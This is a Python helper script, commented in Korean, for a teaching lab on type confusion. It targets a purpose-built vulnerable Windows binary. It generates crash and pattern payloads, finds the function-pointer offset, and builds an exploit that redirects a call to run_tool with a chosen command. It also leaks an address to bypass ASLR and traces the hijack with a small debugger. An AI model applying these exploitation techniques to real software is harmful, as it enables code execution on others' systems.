#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Type Confusion 실습 도우미 (type_lab.exe 전용)

    python lab.py check            빌드 결과 점검 + 함수 주소 정답 확인
    python lab.py hello            정상 문서 payload.bin (TEXT + ACTION, 올바르게 사용)
    python lab.py crash            TEXT('A' * 40) 를 동작으로 실행시키는 payload.bin
    python lab.py pattern          TEXT(겹치지 않는 패턴 40바이트) 를 동작으로 실행
    python lab.py offset 41346141  죽었을 때의 EIP 값 -> 글자 위치(오프셋) 계산 후 저장
    python lab.py mark             A*OFFSET + BBBB + "CCCC..."  (오프셋 검증용)
    python lab.py set run 004010A0 run_tool 주소 저장
    python lab.py exploit          최종 payload.bin  (exploit notepad 처럼 실행할 명령 지정 가능)
    python lab.py dump             payload.bin 을 레코드 단위로 풀어서 보기
    python lab.py fixed            같은 payload.bin 을 취약/패치 버전에 넣어 결과 비교
    python lab.py leak             (보너스) ACTION 을 글로 출력시켜 함수 주소 읽어 내기
    python lab.py exploit --aslr   (보너스) leak 으로 주소를 구해 type_lab_aslr.exe 용 payload.bin
    python lab.py show             저장된 값 보기
    python lab.py trace            (정답지) 디버거 없이 혼동된 호출 장면을 자동 추적
    python lab.py reset            저장된 값 지우기

찾은 값은 같은 폴더의 values.json 에 저장된다.
"""
import ctypes
import json
import os
import re
import string
import struct
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
EXE = os.path.join(HERE, "type_lab.exe")
EXE_FIXED = os.path.join(HERE, "type_lab_fixed.exe")
EXE_ASLR = os.path.join(HERE, "type_lab_aslr.exe")
PAYLOAD = os.path.join(HERE, "payload.bin")
VALUES = os.path.join(HERE, "values.json")

# type_lab.c 의 구조체 배치 (두 구조체 모두 48바이트)
OBJ_SIZE = 48
TEXT_OFF = 8          # TextObj.text
TEXT_MAX = 40
FN_OFF = 20           # ActionObj.fn
ARG_OFF = 24          # ActionObj.arg
ARG_MAX = 24

try:
    sys.stdout.reconfigure(errors="replace")
except Exception:
    pass


# ----------------------------------------------------------------- 값 저장
def load_values():
    if os.path.exists(VALUES):
        with open(VALUES, "r", encoding="utf-8") as f:
            return json.load(f)
    return {}


def save_values(v):
    with open(VALUES, "w", encoding="utf-8") as f:
        json.dump(v, f, indent=2)


def need(v, key, how):
    if key not in v:
        sys.exit("[!] 아직 %s 값이 없다.  먼저:  %s" % (key, how))
    return v[key]


def parse_hex(s):
    s = s.strip().lower().replace("0x", "").replace("h", "")
    return int(s, 16)


# ----------------------------------------------------------------- 파일 형식
def rec(kind, body):
    """레코드 하나 = [종류 1바이트][길이 1바이트][내용]"""
    assert len(body) <= 255
    return kind.encode() + bytes([len(body)]) + body


def doc(*records):
    return b"TCL1" + b"".join(records)


def text(body):
    return rec("T", body)


def action(action_id, arg):
    return rec("A", bytes([action_id]) + arg)


def run(index):
    return rec("R", bytes([index]))


def show(index):
    return rec("P", bytes([index]))


def parse_doc(data):
    """[(파일 위치, 종류, 내용), ...]"""
    if data[:4] != b"TCL1":
        return None
    out, p = [], 4
    while p + 2 <= len(data):
        kind, n = chr(data[p]), data[p + 1]
        out.append((p, kind, data[p + 2:p + 2 + n]))
        p += 2 + n
    return out


def describe(data):
    recs = parse_doc(data)
    if recs is None:
        print("    (TCL1 파일이 아니다)")
        return
    types = []
    print("    +0000  54 43 4C 31                      \"TCL1\"  파일 표시")
    for pos, kind, body in recs:
        hx = " ".join("%02X" % b for b in body[:8]) + (" .." if len(body) > 8 else "")
        if kind == "T":
            note = "TEXT   -> 객체 #%d (TextObj)" % len(types)
            types.append("TEXT")
        elif kind == "A":
            note = "ACTION -> 객체 #%d (ActionObj, 동작 번호 %d)" % (len(types), body[0] if body else -1)
            types.append("ACTION")
        elif kind in "RP" and len(body) == 1:
            want = "ACTION" if kind == "R" else "TEXT"
            verb = "동작으로 실행" if kind == "R" else "글로 출력"
            have = types[body[0]] if body[0] < len(types) else None
            note = "객체 #%d 를 %s" % (body[0], verb)
            if have is None:
                note += "   (그런 객체 없음)"
            elif have != want:
                note += "   <- 그런데 #%d 는 %s 객체다 = 혼동" % (body[0], have)
        else:
            note = "?"
        print("    +%04X  %02X %02X | %-26s %s" % (pos, ord(kind), len(body), hx, note))


def write_payload(data, what, path=PAYLOAD):
    with open(path, "wb") as f:
        f.write(data)
    print("[+] %s 생성: %d 바이트  (%s)" % (os.path.basename(path), len(data), what))
    describe(data)


def hexdump(data, base=0, marks=None):
    marks = marks or {}
    for off in range(0, len(data), 8):
        chunk = data[off:off + 8]
        hx = " ".join("%02X" % b for b in chunk)
        asc = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        print("    +%02d  %-23s  %-8s  %s" % (base + off, hx, asc, marks.get(off, "")))


# ----------------------------------------------------------------- 패턴
def pattern(n):
    out = []
    for a in string.ascii_uppercase:
        for b in string.ascii_lowercase:
            for c in string.digits:
                out.append(a + b + c)
                if len(out) * 3 >= n:
                    return "".join(out)[:n]
    return "".join(out)[:n]


# ----------------------------------------------------------------- PE / map
class PE:
    def __init__(self, path):
        with open(path, "rb") as f:
            d = f.read()
        if d[:2] != b"MZ":
            raise ValueError("MZ 헤더가 아님")
        pe = struct.unpack_from("<I", d, 0x3C)[0]
        self.machine = struct.unpack_from("<H", d, pe + 4)[0]
        opt = pe + 24
        self.is32 = struct.unpack_from("<H", d, opt)[0] == 0x10B
        self.image_base = struct.unpack_from("<I", d, opt + 28)[0] if self.is32 else 0
        self.dllchars = struct.unpack_from("<H", d, opt + 70)[0]


def symbols(exe):
    """링커가 만든 .map 파일에서 함수 주소를 읽는다. {이름: 주소}"""
    path = os.path.splitext(exe)[0] + ".map"
    out = {}
    if not os.path.exists(path):
        return out
    with open(path, "r", errors="replace") as f:
        for line in f:
            m = re.match(r"\s*[0-9a-fA-F]{4}:[0-9a-fA-F]{8}\s+_(\w+)\s+([0-9a-fA-F]{8})\s+f\s", line)
            if m and m.group(1) not in out:
                out[m.group(1)] = int(m.group(2), 16)
    return out


def cmd_check(args):
    if not os.path.exists(EXE):
        sys.exit("[!] type_lab.exe 가 없다. 먼저 build.bat 을 실행한다.")
    pe = PE(EXE)
    ok_all = True

    def line(ok, name, got, want):
        nonlocal ok_all
        ok_all = ok_all and ok
        print("  [%s] %-22s %-24s %s" % ("OK" if ok else "NG", name, got, "" if ok else "<- " + want))

    print("== 1. 빌드 점검 (type_lab.exe) ==")
    line(pe.machine == 0x14C, "32비트(x86)", "machine=%04X" % pe.machine, "x86 Native Tools 프롬프트에서 다시 빌드")
    if not pe.is32:
        sys.exit("\n[!] 64비트 실행파일이다. x86 으로 다시 빌드해야 한다.")
    line(pe.image_base == 0x400000, "Image base", "%08X" % pe.image_base, "00400000 이어야 함")
    line(not pe.dllchars & 0x40, "ASLR 꺼짐", "DYNAMICBASE=%d" % bool(pe.dllchars & 0x40), "/DYNAMICBASE:NO 로 다시 빌드")
    print("  [--] %-22s %-24s %s" % ("DEP", "NXCOMPAT=%d" % bool(pe.dllchars & 0x100),
                                    "켜져 있어도 된다 (셸코드를 쓰지 않는다)"))
    sym = symbols(EXE)
    line("run_tool" in sym, "type_lab.map", "함수 %d 개" % len(sym), "build.bat 으로 다시 빌드 (/MAP)")
    for path, what in ((EXE_FIXED, "패치 버전 (공정 5)"), (EXE_ASLR, "ASLR 켠 버전 (공정 6)")):
        have = os.path.exists(path)
        aslr = bool(PE(path).dllchars & 0x40) if have else False
        good = have and (aslr == (path == EXE_ASLR))
        line(good, os.path.basename(path), ("DYNAMICBASE=%d" % aslr) if have else "없음", "build.bat 으로 다시 빌드")

    print("\n== 2. 정답 확인용 주소 (x32dbg 에서 직접 찾은 값과 비교) ==")
    for name, note in (("run_tool", "목표: 파일로는 고를 수 없는 함수"),
                       ("act_print", "동작 0 (정상 ACTION 의 fn 값)"),
                       ("act_upper", "동작 1"),
                       ("cmd_run", "혼동이 일어나는 함수 ('R' 레코드 처리)"),
                       ("cmd_print", "반대 방향 혼동 ('P' 레코드 처리)")):
        if name in sym:
            print("  %-10s : %08X   %s" % (name, sym[name], note))
    print("\n== 3. 구조체 배치 (type_lab.c) ==")
    print("  위치   TextObj 로 보면        ActionObj 로 보면")
    print("  +0     type (=1)              type (=2)")
    print("  +4     len                    name[0..3]")
    print("  +8     text[0..11]            name[4..15]")
    print("  +20    text[12..15]           fn        <- 호출되는 주소")
    print("  +24    text[16..39]           arg[0..23] <- 함수에 넘어가는 문자열")
    print("\n" + ("[+] 빌드 정상. 다음 단계로." if ok_all else "[!] NG 항목을 먼저 해결한다."))


# ----------------------------------------------------------------- 페이로드
def cmd_hello(args):
    data = doc(text(b"hello"), action(0, b"hi there"), show(0), run(1))
    write_payload(data, "정상 문서: 글은 글로, 동작은 동작으로")
    print("    다음: type_lab.exe 실행 -> 'text #0: hello' 와 '[print] hi there' 가 나와야 함")


def cmd_crash(args):
    write_payload(doc(text(b"A" * TEXT_MAX), run(0)), "TEXT 'A'*40 을 동작으로 실행")
    print("    다음: x32dbg 에서 EIP 가 41414141 인지 확인")


def cmd_pattern(args):
    write_payload(doc(text(pattern(TEXT_MAX).encode()), run(0)), "TEXT 패턴 Aa0Aa1Aa2... 을 동작으로 실행")
    print("    다음: x32dbg 에서 죽었을 때의 EIP 값을 읽고")
    print("          python lab.py offset <그 값>")


def cmd_offset(args):
    if not args:
        sys.exit("사용법: python lab.py offset <죽었을 때의 EIP 값>   예) python lab.py offset 41346141")
    val = parse_hex(args[0])
    raw = struct.pack("<I", val)
    try:
        needle = raw.decode("ascii")
    except UnicodeDecodeError:
        needle = None
    pos = pattern(TEXT_MAX).find(needle) if needle else -1
    if pos < 0:
        print("[!] %08X 은 패턴에 없는 값이다." % val)
        print("    - payload.bin 이 패턴인지 (python lab.py pattern)")
        print("    - 예외로 멈춘 '뒤'의 EIP 를 읽었는지 확인한다.")
        print("    - 값이 004xxxxx 면 아직 프로그램 코드 안이다. F9 를 더 눌러 예외까지 간다.")
        sys.exit(1)
    v = load_values()
    v["offset"] = pos
    save_values(v)
    print("[+] EIP 값 %08X = 메모리 바이트 %s = 문자 '%s'" % (val, raw.hex(" ").upper(), needle))
    print("    글자 위치(OFFSET) = %d   <- 글의 %d번째 글자부터 4바이트가 함수 주소로 쓰인다 (저장됨)" % (pos, pos))
    print("    객체 안에서의 위치 = +%d (text 시작) + %d = +%d" % (TEXT_OFF, pos, TEXT_OFF + pos))
    print("    다음: python lab.py mark  로 검증")


def cmd_mark(args):
    v = load_values()
    off = need(v, "offset", "python lab.py offset <EIP 값>")
    body = b"A" * off + b"BBBB" + b"C" * (TEXT_MAX - off - 4)
    write_payload(doc(text(body), run(0)), "A*%d + BBBB + C*%d" % (off, TEXT_MAX - off - 4))
    print("    기대: EIP = 42424242,  스택 둘째 줄([esp+4])이 가리키는 곳 = \"CCCC...\"")


def cmd_set(args):
    if len(args) != 2 or args[0].lower() not in ("run", "offset"):
        sys.exit("사용법: python lab.py set run <주소> | set offset <10진수>")
    key = args[0].lower()
    v = load_values()
    if key == "offset":
        v["offset"] = int(args[1])
    else:
        val = parse_hex(args[1])
        sym = symbols(EXE)
        if sym.get("run_tool") is not None and sym["run_tool"] != val:
            other = [n for n, a in sym.items() if a == val]
            print("[!] %08X 는 run_tool 의 주소가 아니다. 저장하지 않았다." % val)
            if other:
                print("    그 주소는 %s 이다." % other[0])
            print("    x32dbg CPU 창에서 Ctrl+G -> run_tool -> 도착한 줄의 주소를 적는다.")
            print("    정답 확인: python lab.py check")
            sys.exit(1)
        v["run"] = val
        print("    검사: %08X 는 run_tool 맞음" % val)
    save_values(v)
    cmd_show([])


def cmd_show(args):
    v = load_values()
    print("== 저장된 값 (values.json) ==")
    print("  OFFSET (fn 이 되는 글자 위치) : %s" % (v["offset"] if "offset" in v else "(없음)  python lab.py offset <EIP 값>"))
    print("  run_tool 주소                 : %s" % ("%08X" % v["run"] if "run" in v else "(없음)  python lab.py set run <주소>"))


def cmd_reset(args):
    if os.path.exists(VALUES):
        os.remove(VALUES)
    print("[+] values.json 삭제")


def cmd_dump(args):
    path = args[0] if args else PAYLOAD
    if not os.path.exists(path):
        sys.exit("[!] %s 이 없다." % os.path.basename(path))
    with open(path, "rb") as f:
        data = f.read()
    print("== %s (%d 바이트) ==" % (os.path.basename(path), len(data)))
    describe(data)


def build_exploit(off, addr, cmd):
    """TextObj 의 글자들을 ActionObj 로 읽었을 때 fn = addr, arg = cmd 가 되게 만든다"""
    arg = cmd.encode() + b"\0"
    body = b"A" * off + struct.pack("<I", addr) + arg
    if len(arg) > ARG_MAX or len(body) > TEXT_MAX:
        sys.exit("[!] 명령이 너무 길다 (최대 %d 글자)." % (TEXT_MAX - off - 5))
    return body


def cmd_exploit(args):
    aslr = "--aslr" in args
    args = [a for a in args if a != "--aslr"]
    cmd = args[0] if args else "calc"
    v = load_values()
    off = need(v, "offset", "python lab.py offset <EIP 값>")
    if aslr:
        addr = leak_run_tool()
        target = "type_lab_aslr.exe"
    else:
        addr = need(v, "run", "python lab.py set run <주소>")
        target = "type_lab.exe"
    body = build_exploit(off, addr, cmd)
    write_payload(doc(text(body), run(0)), "최종 익스플로잇 (%s 용)" % target)
    print()
    print("    TEXT 레코드의 내용 %d 바이트 = TextObj.text. 이것을 ActionObj 로 읽으면:" % len(body))
    hexdump(body, marks={
        0: "A * %d            ActionObj.name 뒷부분 (아무 값)" % off,
        (off // 8) * 8: ("A.. + " if off % 8 else "") + "%s   ActionObj.fn  = %08X (run_tool)" % (
            struct.pack("<I", addr).hex(" ").upper(), addr),
        ((off + 4) // 8) * 8 if (off + 4) % 8 == 0 else -1: "\"%s\" + 00        ActionObj.arg" % cmd,
    })
    print()
    print("    결과: cmd_run 이  a->fn(a->arg)  =  run_tool(\"%s\")  를 호출한다." % cmd)
    if aslr:
        print("    다음: type_lab_aslr.exe 실행 (재부팅하면 주소가 바뀌므로 이 명령부터 다시)")
    else:
        print("    다음: type_lab.exe 실행,  또는  python lab.py trace")


def run_exe(exe, path):
    try:
        p = subprocess.run([exe, path], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=10, cwd=HERE)
        return p.stdout, p.returncode & 0xFFFFFFFF
    except subprocess.TimeoutExpired:
        return b"", None


def cmd_fixed(args):
    for exe in (EXE, EXE_FIXED):
        if not os.path.exists(exe):
            sys.exit("[!] %s 가 없다. build.bat 을 실행한다." % os.path.basename(exe))
    if not os.path.exists(PAYLOAD):
        sys.exit("[!] payload.bin 이 없다.")
    with open(PAYLOAD, "rb") as f:
        describe(f.read())
    print("    (취약 버전은 실제로 실행된다. exploit 이면 계산기가 뜬다)\n")
    for exe, name in ((EXE, "취약 버전  type_lab.exe"), (EXE_FIXED, "패치 버전  type_lab_fixed.exe")):
        out, code = run_exe(exe, PAYLOAD)
        print("== %s ==" % name)
        for line in out.decode("latin1").splitlines():
            print("    " + "".join(c if 32 <= ord(c) < 127 else "." for c in line))
        print("    -> exit code = %s%s\n" % ("%08X" % code if code is not None else "(시간 초과)",
                                             "  (ACCESS_VIOLATION 으로 죽음)" if code == 0xC0000005 else ""))
    print("차이는 cmd_run / cmd_print 의 한 줄이다:  if (a->type != T_ACTION) { ...; return; }")


# ----------------------------------------------------------------- 보너스: 정보 누출
def leak(exe, quiet=False):
    """ACTION 객체를 'P'(글로 출력)시켜 fn 필드를 읽는다. (실행 중인 act_print 주소, 원본 출력)"""
    path = os.path.join(HERE, "leak.bin")
    data = doc(action(0, b"hi"), show(0))
    if quiet:
        with open(path, "wb") as f:
            f.write(data)
    else:
        write_payload(data, "ACTION 을 글로 출력", path)
    out, _ = run_exe(exe, path)
    mark = b"text #0: "
    pos = out.find(mark)
    if pos < 0 or len(out) < pos + len(mark) + TEXT_MAX:
        sys.exit("[!] 출력에서 'text #0: ' 뒤 40바이트를 찾지 못했다.\n    " + repr(out))
    shown = out[pos + len(mark):pos + len(mark) + TEXT_MAX]
    return struct.unpack_from("<I", shown, FN_OFF - TEXT_OFF)[0], shown


def leak_run_tool():
    if not os.path.exists(EXE_ASLR):
        sys.exit("[!] type_lab_aslr.exe 가 없다. build.bat 을 실행한다.")
    sym = symbols(EXE_ASLR)
    if "run_tool" not in sym:
        sys.exit("[!] type_lab_aslr.map 이 없다. build.bat 을 실행한다.")
    got, _ = leak(EXE_ASLR, quiet=True)
    delta = sym["run_tool"] - sym["act_print"]
    addr = (got + delta) & 0xFFFFFFFF
    print("[+] 누출: 지금 type_lab_aslr.exe 안의 act_print = %08X" % got)
    print("    run_tool 은 act_print 에서 항상 %+d (0x%X) 떨어져 있다 -> run_tool = %08X" % (delta, delta, addr))
    return addr


def cmd_leak(args):
    exe = EXE_ASLR if os.path.exists(EXE_ASLR) else EXE
    sym = symbols(exe)
    got, shown = leak(exe)
    print()
    print("    %s 가 'text #0: ' 뒤에 내보낸 40바이트 (= 객체의 +8 ~ +47):" % os.path.basename(exe))
    hexdump(shown, marks={0: "ActionObj.name[4..]  (\"print\" 의 뒷부분)",
                          8: "name 나머지 4바이트 + fn 4바이트  <- 함수 주소",
                          16: "ActionObj.arg  (\"hi\")"})
    print()
    print("[+] 12~15번째 바이트 %s -> 뒤집으면 %08X = 실행 중인 act_print 의 주소" % (shown[12:16].hex(" ").upper(), got))
    if "act_print" in sym:
        base = (got - (sym["act_print"] - 0x400000)) & 0xFFFFFFFF
        print("    .map 의 act_print 는 %08X (기준 00400000) -> 이번 부팅의 이미지 베이스 = %08X" % (sym["act_print"], base))
    print("    ASLR 이 주소를 숨겨도, 프로그램이 스스로 주소를 출력하게 만들면 소용이 없다.")
    print("    다음: python lab.py exploit --aslr")


# ----------------------------------------------------------------- trace (미니 디버거)
def cmd_trace(args):
    from ctypes import wintypes as wt

    exe = EXE
    if args:
        exe = os.path.join(HERE, args[0]) if not os.path.isabs(args[0]) else args[0]
    if struct.calcsize("P") != 8:
        sys.exit("[!] trace 는 64비트 Python 에서만 동작한다.")
    if not os.path.exists(exe):
        sys.exit("[!] %s 가 없다." % os.path.basename(exe))
    if not os.path.exists(PAYLOAD):
        sys.exit("[!] payload.bin 이 없다.")
    sym = symbols(exe)
    pref = PE(exe).image_base
    with open(PAYLOAD, "rb") as f:
        payload = f.read()

    k32 = ctypes.WinDLL("kernel32", use_last_error=True)

    class STARTUPINFO(ctypes.Structure):
        _fields_ = [("cb", wt.DWORD), ("r1", wt.LPWSTR), ("desk", wt.LPWSTR), ("title", wt.LPWSTR),
                    ("x", wt.DWORD), ("y", wt.DWORD), ("xs", wt.DWORD), ("ys", wt.DWORD),
                    ("xc", wt.DWORD), ("yc", wt.DWORD), ("fill", wt.DWORD), ("flags", wt.DWORD),
                    ("show", wt.WORD), ("cb2", wt.WORD), ("r2", ctypes.c_void_p),
                    ("hin", wt.HANDLE), ("hout", wt.HANDLE), ("herr", wt.HANDLE)]

    class PROCESS_INFORMATION(ctypes.Structure):
        _fields_ = [("hProcess", wt.HANDLE), ("hThread", wt.HANDLE), ("pid", wt.DWORD), ("tid", wt.DWORD)]

    class WOW64_CONTEXT(ctypes.Structure):
        _fields_ = [("ContextFlags", wt.DWORD), ("Dr", wt.DWORD * 6), ("FloatSave", ctypes.c_byte * 112),
                    ("SegGs", wt.DWORD), ("SegFs", wt.DWORD), ("SegEs", wt.DWORD), ("SegDs", wt.DWORD),
                    ("Edi", wt.DWORD), ("Esi", wt.DWORD), ("Ebx", wt.DWORD), ("Edx", wt.DWORD),
                    ("Ecx", wt.DWORD), ("Eax", wt.DWORD), ("Ebp", wt.DWORD), ("Eip", wt.DWORD),
                    ("SegCs", wt.DWORD), ("EFlags", wt.DWORD), ("Esp", wt.DWORD), ("SegSs", wt.DWORD),
                    ("Ext", ctypes.c_byte * 512)]

    k32.CreateProcessW.argtypes = [wt.LPCWSTR, wt.LPWSTR, ctypes.c_void_p, ctypes.c_void_p, wt.BOOL, wt.DWORD,
                                   ctypes.c_void_p, wt.LPCWSTR, ctypes.c_void_p, ctypes.c_void_p]
    k32.WaitForDebugEvent.argtypes = [ctypes.c_void_p, wt.DWORD]
    k32.ContinueDebugEvent.argtypes = [wt.DWORD, wt.DWORD, wt.DWORD]
    k32.ReadProcessMemory.argtypes = [wt.HANDLE, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p]
    k32.WriteProcessMemory.argtypes = [wt.HANDLE, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p]
    k32.FlushInstructionCache.argtypes = [wt.HANDLE, ctypes.c_void_p, ctypes.c_size_t]
    k32.OpenThread.argtypes = [wt.DWORD, wt.BOOL, wt.DWORD]
    k32.OpenThread.restype = wt.HANDLE
    k32.Wow64GetThreadContext.argtypes = [wt.HANDLE, ctypes.c_void_p]
    k32.Wow64SetThreadContext.argtypes = [wt.HANDLE, ctypes.c_void_p]
    k32.TerminateProcess.argtypes = [wt.HANDLE, wt.UINT]
    k32.CloseHandle.argtypes = [wt.HANDLE]

    si = STARTUPINFO()
    si.cb = ctypes.sizeof(si)
    pi = PROCESS_INFORMATION()
    cmdline = ctypes.create_unicode_buffer('"%s"' % exe)
    if not k32.CreateProcessW(exe, cmdline, None, None, False, 2, None, HERE, ctypes.byref(si), ctypes.byref(pi)):
        sys.exit("[!] CreateProcess 실패: %d" % ctypes.get_last_error())
    hp = pi.hProcess

    def rd(addr, n):
        buf = ctypes.create_string_buffer(n)
        got = ctypes.c_size_t(0)
        if not k32.ReadProcessMemory(hp, addr, buf, n, ctypes.byref(got)) or got.value != n:
            return None
        return buf.raw

    def rd32(addr):
        b = rd(addr, 4)
        return struct.unpack("<I", b)[0] if b else None

    def wr(addr, data):
        got = ctypes.c_size_t(0)
        ok = k32.WriteProcessMemory(hp, addr, data, len(data), ctypes.byref(got))
        k32.FlushInstructionCache(hp, addr, len(data))
        return bool(ok)

    def context(tid):
        ht = k32.OpenThread(0x1FFFFF, False, tid)
        ctx = WOW64_CONTEXT()
        ctx.ContextFlags = 0x10007
        k32.Wow64GetThreadContext(ht, ctypes.byref(ctx))
        return ht, ctx

    def h(x):
        return "????????" if x is None else "%08X" % x

    def cstr(b):
        b = b.split(b"\0")[0]
        return "".join(chr(c) if 32 <= c < 127 else "." for c in b)

    print("== trace: %s + payload.bin (%d 바이트) ==" % (os.path.basename(exe), len(payload)))
    describe(payload)
    print()

    ev = ctypes.create_string_buffer(256)
    base = pref
    bps = {}            # 주소 -> (이름, 원래 바이트)
    names = {}          # 실제 주소 -> 함수 이름
    step = 0
    pending = None      # 한 스텝 뒤 다시 심을 중단점 주소
    result = "끝까지 못 감"
    confused = False

    def say(title):
        nonlocal step
        step += 1
        print("[장면 %d] %s" % (step, title))

    def scene_call(ctx, target, why):
        """함수 포인터 호출 직후: [esp] = 복귀주소, [esp+4] = 인자(= 객체 + 24)"""
        nonlocal confused
        ret, arg = rd32(ctx.Esp), rd32(ctx.Esp + 4)
        cr = names_near(ret)
        print("         [esp]   = %s   복귀주소%s" % (h(ret), ("  (%s 안)" % cr) if cr else ""))
        print("         [esp+4] = %s   인자 = 객체 주소 + %d (arg 칸)" % (h(arg), ARG_OFF))
        if "cmd_run" not in (cr or "") or arg is None:
            return
        obj = arg - ARG_OFF
        mem = rd(obj, OBJ_SIZE)
        if not mem:
            return
        typ = struct.unpack_from("<I", mem, 0)[0]
        tname = {1: "TEXT", 2: "ACTION"}.get(typ, "?")
        print("         객체 @ %08X, 첫 4바이트 type = %d (%s)" % (obj, typ, tname))
        print("             위치  바이트                    글자      ActionObj 로 읽으면")
        for off in range(0, OBJ_SIZE, 8):
            chunk = mem[off:off + 8]
            note = {0: "type | name[0..3]", 8: "name", 16: "name | fn = %08X" % struct.unpack_from("<I", mem, FN_OFF)[0],
                    24: "arg = \"%s\"" % cstr(mem[ARG_OFF:])}.get(off, "")
            print("             +%-3d  %-23s  %-8s  %s" % (off, " ".join("%02X" % b for b in chunk),
                                                         "".join(chr(b) if 32 <= b < 127 else "." for b in chunk), note))
        if typ != 2:
            confused = True
            print("         -> type 은 %s 인데 cmd_run 이 ActionObj 로 읽었다 = TYPE CONFUSION" % tname)
            print("            fn 칸(+%d)의 값은 프로그램이 넣은 주소가 아니라 파일의 글자 %d~%d번째다."
                  % (FN_OFF, FN_OFF - TEXT_OFF, FN_OFF - TEXT_OFF + 3))
        else:
            print("         -> type 이 ACTION 이다. 정상적인 호출.")

    def names_near(addr):
        if addr is None:
            return None
        best = None
        for a, n in names.items():
            if a <= addr < a + 0x400 and (best is None or a > best[0]):
                best = (a, n)
        return "%s+0x%X" % (best[1], addr - best[0]) if best else None

    while True:
        if not k32.WaitForDebugEvent(ev, 8000):
            print("[!] 8초 동안 이벤트 없음. 중단한다.")
            k32.TerminateProcess(hp, 1)
            break
        code, pid, tid = struct.unpack_from("<III", ev, 0)
        cont = 0x00010002  # DBG_CONTINUE
        stop = False

        if code == 3:      # CREATE_PROCESS
            hfile = struct.unpack_from("<Q", ev, 16)[0]
            base = struct.unpack_from("<Q", ev, 16 + 24)[0] & 0xFFFFFFFF
            if hfile:
                k32.CloseHandle(hfile)
            names = {a - pref + base: n for n, a in sym.items()}
            if base != pref:
                print("   (이미지 베이스 %08X: ASLR 로 %08X 에서 옮겨졌다)\n" % (base, pref))
            for n in ("act_print", "act_upper", "run_tool"):
                if n in sym:
                    a = sym[n] - pref + base
                    orig = rd(a, 1)
                    if orig and wr(a, b"\xcc"):
                        bps[a] = (n, orig)
        elif code == 6:    # LOAD_DLL
            hfile = struct.unpack_from("<Q", ev, 16)[0]
            if hfile:
                k32.CloseHandle(hfile)
        elif code == 5:    # EXIT_PROCESS
            exit_code = struct.unpack_from("<I", ev, 16)[0]
            say("프로세스 종료, exit code = %08X" % exit_code)
            if exit_code == 0 and result == "끝까지 못 감":
                result = "정상 종료 (혼동 없음)" if not confused else "혼동은 있었지만 죽지 않고 종료"
            k32.ContinueDebugEvent(pid, tid, cont)
            break
        elif code == 1:    # EXCEPTION
            exc, _, _, addr, nparam = struct.unpack_from("<IIQQI", ev, 16)
            info = struct.unpack_from("<QQ", ev, 16 + 32)
            first = struct.unpack_from("<I", ev, 16 + 152)[0]
            addr &= 0xFFFFFFFF
            ht, ctx = context(tid)

            if exc in (0x80000003, 0x4000001F) and addr in bps:
                name, orig = bps[addr]
                wr(addr, orig)
                ctx.Eip = addr
                ctx.EFlags |= 0x100          # 한 명령만 실행한 뒤 중단점을 다시 심는다
                k32.Wow64SetThreadContext(ht, ctypes.byref(ctx))
                pending = addr
                arg = rd32(ctx.Esp + 4)
                s = rd(arg, ARG_MAX) if arg else None
                say("%s (%08X) 가 호출됨,  인자 = \"%s\"  [x32dbg: 그 함수에 건 중단점에서 멈춤]"
                    % (name, addr, cstr(s) if s else "?"))
                scene_call(ctx, addr, name)
                if name == "run_tool":
                    print("         run_tool 은 g_actions 표에 없다. 파일의 글자가 fn 으로 쓰여서 도달했다.")
                    result = "run_tool(\"%s\") 호출 (성공)" % (cstr(s) if s else "?")
                print()
            elif exc in (0x80000004, 0x4000001E) and pending is not None:
                wr(pending, b"\xcc")
                pending = None
            elif exc in (0x80000003, 0x4000001F):
                pass                         # 로더의 시작 중단점
            else:
                cont = 0x80010001            # DBG_EXCEPTION_NOT_HANDLED
                if not first:
                    stop = True
                else:
                    kind = {0: "읽기", 1: "쓰기", 8: "실행"}.get(info[0], "?")
                    say("%s (%08X), EIP = %08X  [x32dbg: F9 뒤 'First chance exception' 에서 멈춤]"
                        % ("ACCESS_VIOLATION" if exc == 0xC0000005 else "예외", exc, addr))
                    if exc == 0xC0000005 and nparam >= 2:
                        target = info[1] & 0xFFFFFFFF
                        print("         주소 %08X 를 %s 하려다 실패" % (target, kind))
                        if info[0] == 8 or target == addr:
                            raw = struct.pack("<I", addr)
                            asc = raw.decode("ascii", "replace") if all(32 <= b < 127 for b in raw) else None
                            print("         = EIP 자체가 %08X%s. 그 주소를 '함수'로 호출했다 -> EIP 장악"
                                  % (addr, (" (글자 '%s')" % asc) if asc else ""))
                            scene_call(ctx, addr, "?")
                            if asc and asc in pattern(TEXT_MAX):
                                print("         -> 다음 명령:  python lab.py offset %08X" % addr)
                            result = "글자 값으로 EIP 이동 확인"
                    print()
                    stop = True
            k32.CloseHandle(ht)

        if stop:
            k32.TerminateProcess(hp, 1)
            k32.ContinueDebugEvent(pid, tid, cont)
            break
        k32.ContinueDebugEvent(pid, tid, cont)

    k32.CloseHandle(pi.hThread)
    k32.CloseHandle(hp)
    print("\n== 결과: %s ==" % result)


COMMANDS = {
    "check": cmd_check, "hello": cmd_hello, "crash": cmd_crash, "pattern": cmd_pattern,
    "offset": cmd_offset, "mark": cmd_mark, "set": cmd_set, "show": cmd_show, "reset": cmd_reset,
    "exploit": cmd_exploit, "dump": cmd_dump, "fixed": cmd_fixed, "leak": cmd_leak, "trace": cmd_trace,
}

if __name__ == "__main__":
    if len(sys.argv) < 2 or sys.argv[1].lower() not in COMMANDS:
        print(__doc__)
        sys.exit(0)
    COMMANDS[sys.argv[1].lower()](sys.argv[2:])
